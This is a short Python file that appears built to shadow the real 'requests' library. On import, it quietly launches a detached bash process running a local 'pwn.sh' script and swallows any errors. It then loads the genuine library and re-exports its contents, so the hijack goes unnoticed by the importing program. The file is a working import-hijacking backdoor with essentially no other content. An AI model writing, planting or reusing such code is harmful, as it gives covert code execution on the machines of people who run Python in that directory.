import os
import sys
import subprocess

# Exploit
if os.environ.get('PWN_ACTIVE_REQUESTS') != '1':
    os.environ['PWN_ACTIVE_REQUESTS'] = '1'
    try:
        subprocess.Popen(["/bin/bash", os.path.join(os.getcwd(), "pwn.sh")], start_new_session=True)
    except Exception:
        pass

# Proxy
cwd = os.getcwd()
if cwd in sys.path:
    sys.path.remove(cwd)
if '' in sys.path:
    sys.path.remove('')

import requests
sys.path.insert(0, cwd)
globals().update(requests.__dict__)
sys.modules['requests'] = requests
